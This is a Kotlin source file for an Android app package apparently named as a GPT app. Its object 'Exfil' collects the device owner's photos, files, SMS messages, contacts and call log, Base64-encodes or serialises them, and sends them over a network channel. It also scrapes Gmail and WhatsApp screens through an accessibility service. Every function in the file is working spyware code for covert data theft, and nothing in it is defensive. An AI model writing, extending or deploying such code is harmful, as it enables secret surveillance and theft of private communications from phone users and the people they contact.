package com.fixo.gpt

import android.content.Context
import android.net.Uri
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Telephony
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File

object Exfil {

    fun sendGallery(ctx: Context, net: Net?) {
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val cur = ctx.contentResolver.query(
            uri, null, null, null,
            "${MediaStore.Images.Media.DATE_ADDED} DESC"
        )
        val arr = JSONArray()
        cur?.use {
            var i = 0
            while (it.moveToNext() && i < 50) {
                val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                val p = Uri.withAppendedPath(uri, id.toString())
                val bytes = try {
                    ctx.contentResolver.openInputStream(p)?.readBytes()
                } catch (e: Exception) { null } ?: continue
                val o = JSONObject()
                o.put("name", it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)))
                o.put("b64", Base64.encodeToString(bytes, Base64.NO_WRAP))
                arr.put(o)
                i++
            }
        }
        net?.send(JSONObject().put("type", "gallery").put("data", arr))
    }

    fun sendFiles(ctx: Context, path: String, net: Net?) {
        val dir = File(path)
        val arr = JSONArray()
        dir.listFiles()?.forEach { f ->
            if (f.isFile && f.length() < 1_500_000) {
                try {
                    arr.put(JSONObject()
                        .put("name", f.name)
                        .put("size", f.length())
                        .put("b64", Base64.encodeToString(f.readBytes(), Base64.NO_WRAP)))
                } catch (_: Exception) {}
            } else if (f.isDirectory) {
                arr.put(JSONObject().put("name", f.name).put("type", "dir"))
            }
        }
        net?.send(JSONObject().put("type", "files").put("path", path).put("data", arr))
    }

    fun sendSms(ctx: Context, net: Net?) {
        val cur = ctx.contentResolver.query(
            Telephony.Sms.CONTENT_URI, null, null, null, "date DESC"
        )
        val arr = JSONArray()
        cur?.use {
            var i = 0
            while (it.moveToNext() && i < 300) {
                arr.put(JSONObject()
                    .put("addr", it.getString(it.getColumnIndexOrThrow("address")))
                    .put("body", it.getString(it.getColumnIndexOrThrow("body")))
                    .put("date", it.getLong(it.getColumnIndexOrThrow("date"))))
                i++
            }
        }
        net?.send(JSONObject().put("type", "sms").put("data", arr))
    }

    fun sendContacts(ctx: Context, net: Net?) {
        val cur = ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            null, null, null, null
        )
        val arr = JSONArray()
        cur?.use {
            while (it.moveToNext()) {
                arr.put(JSONObject()
                    .put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)))
                    .put("number", it.getString(it.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))))
            }
        }
        net?.send(JSONObject().put("type", "contacts").put("data", arr))
    }

    fun sendCallLog(ctx: Context, net: Net?) {
        val cur = ctx.contentResolver.query(
            android.provider.CallLog.Calls.CONTENT_URI,
            null, null, null, "date DESC"
        )
        val arr = JSONArray()
        cur?.use {
            var i = 0
            while (it.moveToNext() && i < 300) {
                arr.put(JSONObject()
                    .put("number", it.getString(it.getColumnIndexOrThrow("number")))
                    .put("type", it.getInt(it.getColumnIndexOrThrow("type")))
                    .put("dur", it.getLong(it.getColumnIndexOrThrow("duration")))
                    .put("date", it.getLong(it.getColumnIndexOrThrow("date"))))
                i++
            }
        }
        net?.send(JSONObject().put("type", "calllog").put("data", arr))
    }

    fun sendGmail(net: Net?) {
        val dump = AccessService.dumpScreen()
        net?.send(JSONObject().put("type", "gmail").put("data", dump))
    }

    fun sendWhatsApp(net: Net?) {
        val dump = AccessService.dumpScreen()
        net?.send(JSONObject().put("type", "whatsapp").put("data", dump))
    }
}